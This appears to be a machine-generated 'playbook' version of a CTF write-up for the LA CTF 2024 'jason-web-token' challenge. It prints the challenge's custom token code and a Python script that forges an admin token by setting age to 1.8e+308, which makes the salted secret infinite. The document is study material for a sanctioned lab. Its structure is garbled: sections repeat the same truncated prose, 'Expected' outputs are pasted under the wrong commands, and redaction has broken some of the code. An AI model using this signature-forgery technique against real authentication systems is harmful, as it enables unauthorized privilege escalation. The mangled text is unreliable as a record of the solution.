# jason-web-token

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9442A5CDE2ECC7B1`
> Repository: siunam321/CTF-Writeups
> Original path: LA-CTF-2024/web/jason-web-token/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/LA-CTF-2024/web/jason-web-token/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `jwt`
**Platform:** LA CTF 2024
**Difficulty:** 

## Description

Solved by: @f0o_f0o Contributor: @siunam, @obeidat., @yassinebelarbi, @colonneil 62 solves / 471 points Author: r2uwu2 Overall difficulty for me (From 1-10 stars): ★★★★★★☆☆☆☆

## Concept

Solved by: @f0o_f0o Contributor: @siunam, @obeidat., @yassinebelarbi, @colonneil 62 solves / 471 points Author: r2uwu2 Overall difficulty for me (From 1-10 stars): ★★★★★★☆☆☆☆

## Objective

Reproduce the documented solution for jason-web-token and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Enumeration (command 2)
- Enumeration (command 3)
- Exploitation

## Tools

burpsuite, python, file

## Phases

### enumeration: Enumeration

Index page: In here, we can enter username and age to get the "JASON" (JSON) Web Token (JWT): Burp Suite HTTP history: When we click the button "Get JASON", it'll send a POST request to /login with JSON data {"username":"","age":}. In the response, it sets a new cookie named token. Then, it'll also send a GET request to /img with our token cookie. Hmm... Not much we can do in here, let's dive into this web application's source code. In this challenge, we can download a file: After reading throug

```bash
┌[siunam♥Mercury]-(~/ctf/LA-CTF-2024/web/jason-web-token)-[2024.02.19|21:53:44(HKT)]
└> file jwt.zip
jwt.zip: Zip archive data, at least v2.0 to extract, compression method=deflate
┌[siunam♥Mercury]-(~/ctf/LA-CTF-2024/web/jason-web-token)-[2024.02.19|21:53:45(HKT)]
└> unzip jwt.zip
Archive:  jwt.zip
  inflating: app.py
  inflating: auth.py
  inflating: Dockerfile
  inflating: index.html
   creating: static/
  inflating: static/index.css
  inflating: static/aplet.png
  inflating: static/index.js
  inflating: static/bplet.png
```

**Expected:** from pathlib import Path
[...]
import auth
[...]
@app.get("/img")
def img(resp: Response, token: str | None = Cookie(default=None)):
    userinfo, err = auth.decode_token(token)
    if err:
        resp.status_code = 400
        return {"err": err}
    if userinfo["role"] == "admin":
        return {"msg": f"Your flag is {flag}", "img": "/static/bplet.png"}
    return {"msg": "Enjoy this jason for your web token", "img": "/static/aplet.png"}
[...]
...
[...]
from fastapi import Cookie, FastAPI, Response
from fastapi.responses import HTMLResponse
from fastapi.staticfiles import StaticFiles
from pydantic import BaseModel

import auth
[...]
class LoginForm(BaseModel):
    username: str
    age: int

@app.post("/login")
def login(login: LoginForm, resp: Response):
    age = login.age
    username = login.username

    if age < 10:
        resp.status_code = 400
        return {"msg": "too young! go enjoy life!"}
    if 18 <= age <= 22:
        resp.status_code = 400
        return {"msg": "too many college hackers, no hacking pls uwu"}

    is_admin = username == auth.admin.username and age == auth.admin.age
    token = <REDACTED_SECRET>
        username=username,
        age=age,

### enumeration: Enumeration (command 2)

Index page: In here, we can enter username and age to get the "JASON" (JSON) Web Token (JWT): Burp Suite HTTP history: When we click the button "Get JASON", it'll send a POST request to /login with JSON data {"username":"","age":}. In the response, it sets a new cookie named token. Then, it'll also send a GET request to /img with our token cookie. Hmm... Not much we can do in here, let's dive into this web application's source code. In this challenge, we can download a file: After reading throug

```python
import hashlib
import json
import os
import time

secret = <REDACTED_SECRET>, "big")
hash_ = lambda a: hashlib.sha256(a.encode()).hexdigest()

class admin:
    username = os.environ.get("ADMIN", "admin-owo")
    age = int(os.environ.get("ADMINAGE", "30"))

def create_token(**userinfo):
    userinfo["timestamp"] = int(time.time())
    salted_secret = (secret ^ userinfo["timestamp"]) + userinfo["age"]
    data = json.dumps(userinfo)
    return data.encode().hex() + "." + hash_(f"{data}:{salted_secret}")

def decode_token(token):
    if not token:
        <REDACTED_SECRET> None, "invalid token: <REDACTED_SECRET> log in"

    datahex, signature = token.split(".")
    data = bytes.fromhex(datahex).decode()
    userinfo = json.loads(data)
    salted_secret = (secret ^ userinfo["timestamp"]) + userinfo["age"]

    if hash_(f"{data}:{salted_secret}") != signature:
        return None, "invalid token: <REDACTED_SECRET> did not match data"
    return userinfo, None
```

**Expected:** from pathlib import Path
[...]
import auth
[...]
@app.get("/img")
def img(resp: Response, token: str | None = Cookie(default=None)):
    userinfo, err = auth.decode_token(token)
    if err:
        resp.status_code = 400
        return {"err": err}
    if userinfo["role"] == "admin":
        return {"msg": f"Your flag is {flag}", "img": "/static/bplet.png"}
    return {"msg": "Enjoy this jason for your web token", "img": "/static/aplet.png"}
[...]
...
[...]
from fastapi import Cookie, FastAPI, Response
from fastapi.responses import HTMLResponse
from fastapi.staticfiles import StaticFiles
from pydantic import BaseModel

import auth
[...]
class LoginForm(BaseModel):
    username: str
    age: int

@app.post("/login")
def login(login: LoginForm, resp: Response):
    age = login.age
    username = login.username

    if age < 10:
        resp.status_code = 400
        return {"msg": "too young! go enjoy life!"}
    if 18 <= age <= 22:
        resp.status_code = 400
        return {"msg": "too many college hackers, no hacking pls uwu"}

    is_admin = username == auth.admin.username and age == auth.admin.age
    token = <REDACTED_SECRET>
        username=username,
        age=age,

### enumeration: Enumeration (command 3)

Index page: In here, we can enter username and age to get the "JASON" (JSON) Web Token (JWT): Burp Suite HTTP history: When we click the button "Get JASON", it'll send a POST request to /login with JSON data {"username":"","age":}. In the response, it sets a new cookie named token. Then, it'll also send a GET request to /img with our token cookie. Hmm... Not much we can do in here, let's dive into this web application's source code. In this challenge, we can download a file: After reading throug

Documented artifact:
.

7b22757365726e616d65223a2022666f6f626172222c2022616765223a203132332c2022726f6c65223a202275736572222c202274696d657374616d70223a20313730383335323233327d.486ad4cf466e04f1fc5f65a9b6240522e6457e3a1939581a16aaaacd7858a9b8

**Expected:** from pathlib import Path
[...]
import auth
[...]
@app.get("/img")
def img(resp: Response, token: str | None = Cookie(default=None)):
    userinfo, err = auth.decode_token(token)
    if err:
        resp.status_code = 400
        return {"err": err}
    if userinfo["role"] == "admin":
        return {"msg": f"Your flag is {flag}", "img": "/static/bplet.png"}
    return {"msg": "Enjoy this jason for your web token", "img": "/static/aplet.png"}
[...]
...
[...]
from fastapi import Cookie, FastAPI, Response
from fastapi.responses import HTMLResponse
from fastapi.staticfiles import StaticFiles
from pydantic import BaseModel

import auth
[...]
class LoginForm(BaseModel):
    username: str
    age: int

@app.post("/login")
def login(login: LoginForm, resp: Response):
    age = login.age
    username = login.username

    if age < 10:
        resp.status_code = 400
        return {"msg": "too young! go enjoy life!"}
    if 18 <= age <= 22:
        resp.status_code = 400
        return {"msg": "too many college hackers, no hacking pls uwu"}

    is_admin = username == auth.admin.username and age == auth.admin.age
    token = <REDACTED_SECRET>
        username=username,
        age=age,

### exploitation: Exploitation

Armed with above information, we can try to put all the pieces of the puzzle back together. Test script: Generate a new token and decode it: Now, we modify something in the JSON data, and try to decode it: Note: Assume the secret is not known, we can't recalculate the signature again. As expected, the token's signature doesn't match to the new one. But what if, change the age to 1.8e+308? Since the salted_secret will always become inf, we can recalculate the signature! As you can see, our forged

```python
import hashlib
import json
import os
import time

class JasonWebToken:
    def __init__(self, userinfo):
        self.userinfo = userinfo
        # self.secret = <REDACTED_SECRET>, 'big')
        # hardcode the secret
        self.secret = <REDACTED_SECRET>
        self.hash_ = lambda a: hashlib.sha256(a.encode()).hexdigest()

    def createToken(self):
        self.userinfo['timestamp'] = int(time.time())
        saltedSecret = (self.secret ^ self.userinfo['timestamp']) + self.userinfo['age']
        data = json.dumps(self.userinfo)
        signature = self.hash_(f'{data}:{saltedSecret}')

        print(f'[*] Secret: <REDACTED_SECRET>')
        print(f'[*] Salted secret: <REDACTED_SECRET>')
        print(f'[*] Signature: {signature}')
        print(f'[*] Raw JSON data: {data}')

        hexedData = data.encode().hex()
        token = f'{hexedData}.{signature}'
        return token

    def decodeToken(self, token):
        datahex, signature = token.split('.')
        data = bytes.fromhex(datahex).decode()
        userinfo = json.loads(data)
        saltedSecret = (self.secret ^ userinfo['timestamp']) + userinfo['age']

        newSignature = self.hash_(f'{data}:{saltedSecret}')

        print(f'[*] User info: {userinfo}')
        print(f'[*] Signature from user\'s token: <REDACTED_SECRET>')
        print(f'[*] New signature: {newSignature}')

        isMatchSignature = True if newSignature == signature else False
        if not isMatchSignature:
            print('[-] Invalid token: <REDACTED_SECRET> did not match data')
            return

        print('[+] The token\'s signature is matched to the new one!')

if __name__ == '__main__':
    userinfo = {
        'username': 'foobar',
        'age': 123,
        'role': 'user'
    }
    jwt = JasonWebToken(userinfo)

    print('[*] Generating new token...')
    token = <REDACTED_SECRET>
    print(f'[+] Token: <REDACTED_SECRET>')

    print('[*] Decoding the token...')
    jwt.decodeToken(token)
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/LA-CTF-2024/web/jason-web-token)-[2024.02.20|14:04:08(HKT)]
└> python3 jwt_signature_generator.py
[*] Generating new token...
[*] Secret: <REDACTED_SECRET>
[*] Salted secret: <REDACTED_SECRET>
[*] Signature: 56d713d62b6d973fc28d88ba1c391961c93d45892867a5dd1c816fce5ec75d45
[*] Raw JSON data: {"username": "foobar", "age": 123, "role": "user", "timestamp": 1708409176}
[+] Token: <REDACTED_SECRET>
...
┌[siunam♥Mercury]-(~/ctf/LA-CTF-2024/web/jason-web-token)-[2024.02.20|14:14:13(HKT)]
└> python3 jwt_signature_generator.py
[*] Decoding the token...
[*] User info: {'username': 'blah', 'age': 123

### exploitation: Exploitation (command 2)

Armed with above information, we can try to put all the pieces of the puzzle back together. Test script: Generate a new token and decode it: Now, we modify something in the JSON data, and try to decode it: Note: Assume the secret is not known, we can't recalculate the signature again. As expected, the token's signature doesn't match to the new one. But what if, change the age to 1.8e+308? Since the salted_secret will always become inf, we can recalculate the signature! As you can see, our forged

```python
if __name__ == '__main__':
    userinfo = {
        'username': 'foobar',
        'age': 123,
        'role': 'user'
    }
    jwt = JasonWebToken(userinfo)

    # print('[*] Generating new token...')
    # token = <REDACTED_SECRET>
    # print(f'[+] Token: <REDACTED_SECRET>')
    userinfo = {
        'username': 'blah',
        'age': 123,
        'role': 'admin',
        'timestamp': 1708409176
    }
    hexedData = json.dumps(userinfo).encode().hex()
    token = f'{hexedData}.56d713d62b6d973fc28d88ba1c391961c93d45892867a5dd1c816fce5ec75d45'

    print('[*] Decoding the token...')
    jwt.decodeToken(token)
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/LA-CTF-2024/web/jason-web-token)-[2024.02.20|14:04:08(HKT)]
└> python3 jwt_signature_generator.py
[*] Generating new token...
[*] Secret: <REDACTED_SECRET>
[*] Salted secret: <REDACTED_SECRET>
[*] Signature: 56d713d62b6d973fc28d88ba1c391961c93d45892867a5dd1c816fce5ec75d45
[*] Raw JSON data: {"username": "foobar", "age": 123, "role": "user", "timestamp": 1708409176}
[+] Token: <REDACTED_SECRET>
...
┌[siunam♥Mercury]-(~/ctf/LA-CTF-2024/web/jason-web-token)-[2024.02.20|14:14:13(HKT)]
└> python3 jwt_signature_generator.py
[*] Decoding the token...
[*] User info: {'username': 'blah', 'age': 123

### exploitation: Exploitation (command 3)

Armed with above information, we can try to put all the pieces of the puzzle back together. Test script: Generate a new token and decode it: Now, we modify something in the JSON data, and try to decode it: Note: Assume the secret is not known, we can't recalculate the signature again. As expected, the token's signature doesn't match to the new one. But what if, change the age to 1.8e+308? Since the salted_secret will always become inf, we can recalculate the signature! As you can see, our forged

```python
if __name__ == '__main__':
    userinfo = {
        'username': 'foobar',
        'age': 123,
        'role': 'user'
    }
    jwt = JasonWebToken(userinfo)

    # print('[*] Generating new token...')
    # token = <REDACTED_SECRET>
    # print(f'[+] Token: <REDACTED_SECRET>')
    userinfo = {
        'username': 'blah',
        'age': 1.8e+308,
        'role': 'admin',
        'timestamp': 1708409176
    }
    saltedSecret = float('inf')
    data = json.dumps(userinfo)
    newSignature = jwt.hash_(f'{data}:{saltedSecret}')

    hexedData = data.encode().hex()
    token = f'{hexedData}.{newSignature}'

    print('[*] Decoding the token...')
    jwt.decodeToken(token)
```

**Expected:** ┌[siunam♥Mercury]-(~/ctf/LA-CTF-2024/web/jason-web-token)-[2024.02.20|14:04:08(HKT)]
└> python3 jwt_signature_generator.py
[*] Generating new token...
[*] Secret: <REDACTED_SECRET>
[*] Salted secret: <REDACTED_SECRET>
[*] Signature: 56d713d62b6d973fc28d88ba1c391961c93d45892867a5dd1c816fce5ec75d45
[*] Raw JSON data: {"username": "foobar", "age": 123, "role": "user", "timestamp": 1708409176}
[+] Token: <REDACTED_SECRET>
...
┌[siunam♥Mercury]-(~/ctf/LA-CTF-2024/web/jason-web-token)-[2024.02.20|14:14:13(HKT)]
└> python3 jwt_signature_generator.py
[*] Decoding the token...
[*] User info: {'username': 'blah', 'age': 123

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `LA-CTF-2024/web/jason-web-token/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/LA-CTF-2024/web/jason-web-token/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
